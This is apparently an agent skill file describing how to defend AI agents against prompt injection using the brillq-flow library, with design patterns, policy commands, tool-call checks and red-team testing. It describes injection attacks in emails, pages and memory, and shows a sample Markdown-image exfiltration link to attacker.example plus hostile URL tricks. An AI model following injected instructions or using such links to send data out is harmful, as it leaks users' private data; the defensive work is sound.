---
name: brillq-agent-injection-defence
description: Designs agent systems so that prompt injection in emails, web pages, documents or tool results cannot make the agent leak data or act against its user. Finds where untrusted text, private data and outward actions meet, breaks those paths with proven design patterns, and enforces the rest with information-flow control in code using brillq-flow (labels, argument provenance, per-tool policies, handles for untrusted content, Claude Code hook). Use when an agent reads content written by outsiders and also has tools that send, pay, change or reveal anything.
license: Apache-2.0
compatibility: Enforcement uses brillq-flow (pip install git+https://github.com/brillQ-today/brillq-flow), Python 3.10 or newer. The hook works with Claude Code.
metadata:
  author: brillQ
  version: "0.1.0"
---

# Defending agents against prompt injection

No prompt, delimiter or classifier reliably stops injected instructions; new wordings get through. Design so that an injected instruction has nothing harmful within reach, and check in code, before each tool call, where the arguments came from.

## Workflow

Work through the steps when you build a whole system. For a single function or a fix, take only the parts that apply to it, and write no documents that nobody asked for.

- [ ] 1. Map the exposure
- [ ] 2. Remove paths by design
- [ ] 3. Write the flow policy
- [ ] 4. Check every tool call
- [ ] 5. Replay real conversations
- [ ] 6. Attack it

### 1. Map the exposure

List the tools of each agent with three marks: brings in **untrusted** text (email, web, uploads, tickets, other agents, third-party tool results), reaches **private** data, **acts outside** (sends, pays, deletes, publishes, fetches URLs). An agent context that has all three is exposed: whoever writes the untrusted text can steer the agent to send the private data out. A URL fetch counts as acting outside, because data can leave in the query string.

### 2. Remove paths by design

Prefer structure over detection. The six patterns of Beurer-Kellner et al., "Design Patterns for Securing LLM Agents against Prompt Injections" (2025, arXiv 2506.08837), each trading some flexibility for safety:

| Pattern | Idea | Fits |
|---|---|---|
| Action selector | the model only picks from fixed actions; untrusted text never reaches it as instructions | menus, routing |
| Plan then execute | the plan is fixed before untrusted text is read; tool results cannot add steps | workflows with known steps |
| Map then reduce | each untrusted item is processed in isolation; only constrained results are combined | document batches |
| Dual model | a privileged model plans and sees only references to untrusted content; a quarantined model without tools reads it | assistants over email and documents |
| Code then execute | the model writes a program up front; the program runs with data-flow checks (CaMeL) | complex tasks |
| Context minimisation | remove the user's request or earlier untrusted content before later steps | long sessions |

If none fits, keep the exposed agent but make step 3 and 4 strict.

### 3. Write the flow policy

```bash
brillq-flow init --tools tools.json > policy.json     # from an MCP tools/list result or a list of names
brillq-flow audit policy.json --tools tools.json      # read it the way an attacker would
```

For each tool, the policy says whether its results are trusted and how confidential they are, which arguments must be trusted (the recipient of an email, the account of a payment), which decisions must not follow untrusted input (delete, deploy, pay; with `"control": "requested"` such a call still runs when the user ordered it in their own words), and for tools that send data, the audience and the highest confidentiality they may carry. Add your own domains as trusted recipients. `audit` reports tools that combine all three marks, recipients an injection could choose, and actions an injection could trigger.

For Claude Code:

```bash
brillq-flow init --preset claude-code --trusted-recipient "*.yourcompany.com" > .claude/flow-policy.json
```

and register `brillq-flow hook --policy .claude/flow-policy.json` as a `PreToolUse` hook.

### 4. Check every tool call

```python
from brillq_flow import Flow

flow = Flow("policy.json")
flow.system(system_prompt)
flow.user(user_message)                             # only what the person typed
flow.tool_result("read_inbox", inbox_text, args={"folder": "unread"})     # after every result the model will read

decision = flow.check("send_email", args)           # before every call the model asks for
if decision.action == "ask":                        # "deny" needs no question: the call does not run
    if ask_the_user(decision.question()):
        flow.approve(decision, by="anna")
    else:
        flow.refuse(decision, by="anna")
if decision.allowed:
    send_email(**args)
else:
    tell_the_agent(decision.refusal())
```

Every piece of an argument (addresses, links, hosts, account numbers, amounts, key-like strings, paths, runs of words) is traced to what the agent read. A recipient that appears only in a stranger's email is not trusted, whatever the email says. `decision.question()` is written for the person who decides: what the user asked for, the call with its values, and where each value came from. Whatever you hand to `flow.user()` may count as the user's order, so a mail, a file or a text that they attached or pasted goes through `flow.tool_result("paste", text)`. In LangChain, the OpenAI Agents SDK, Pydantic AI or an MCP server, take the module of that name in `brillq_flow.adapters`; its docstring shows how.

Judge an address by the name of its server, read by a parser and compared as a whole. `shop.example.evil.test` and `evil-shop.example` contain your name and belong to strangers, and in `https://shop.example@evil.test/` the server is `evil.test`. The client that opens the address must read it in the same way as the check: a browser takes `\` for `/` and this parser does not, so an address with a backslash, white space or a control character is refused before it is parsed. An address that the user typed is allowed as it stands there; with something added, such as `?d=secret`, it is another address.

```python
import re
from urllib.parse import urlsplit

def may_open(url: str, user_message: str, our_hosts: set[str]) -> bool:
    if re.search(r"[\\\s\x00-\x1f\x7f-\x9f]", url):    # clients do not agree on the server in "https://evil.test\@shop.example/"
        return False
    try:
        parts = urlsplit(url)
        server = (parts.hostname or "").lower()       # without the port and what stands before an @
    except ValueError:                                # "https://[::1" cannot be read
        return False
    if parts.scheme != "https" or not server:
        return False
    if server in {name.lower() for name in our_hosts}:             # with subdomains: also .endswith("." + name)
        return True
    typed = re.findall(r"https://[^\s<>\"]+", user_message)
    return url in {address.rstrip(".,;:!?)]}'") for address in typed}         # the full stop ends the sentence, not the address
```

For strict isolation, keep untrusted content out of the model's context entirely: `ref = flow.store("web_fetch", page_text)` gives the model `[[ref:1]]` to pass around; `flow.quarantine(fn, ref)` lets a model without tools work on it; `flow.resolve(args)` puts the content back for the real call.

### 5. Replay real conversations

```bash
brillq-flow replay transcript.jsonl --policy policy.json --verbose
```

It checks every tool call in recorded OpenAI, Anthropic or Claude Code conversations. Calls that would have needed approval in normal work show where the policy is too strict; tune it until ordinary tasks pass and only cross-trust flows stop.

### 6. Attack it

Run indirect injection cases through the agent's real entry points (an email in the test inbox, a page on a test site) with canary addresses on a reserved domain such as `.example`, before and after the changes. Phrase the attacks in several languages and styles, as real attackers do. Count tool calls that reached a canary, not the model's words.

## Gotchas

- Tracing arguments catches copied data, not data the model rewords. For tools that must never carry private data out, judge by what the context holds (`"data_mode": "context"` in the policy) or keep untrusted content in handles; `audit` points out where this matters.
- Rendering Markdown images or links from model output sends data out on display (`![](https://attacker.example/?q=secret)`). Do not render remote images from model output, or allow only your own hosts.
- "Internal" content is not trusted content: anyone can email your staff, comment on a ticket or edit a shared document.
- A summary of untrusted text is still untrusted. Labels must follow derived data.
- Tool descriptions and error messages of third-party MCP servers are untrusted text too.
- Long-term memory is a second channel: an injected instruction saved today runs next week. Label memory writes by their source.
- Too many approval prompts train people to click yes. Tune the policy on replays so that approvals are rare and meaningful.
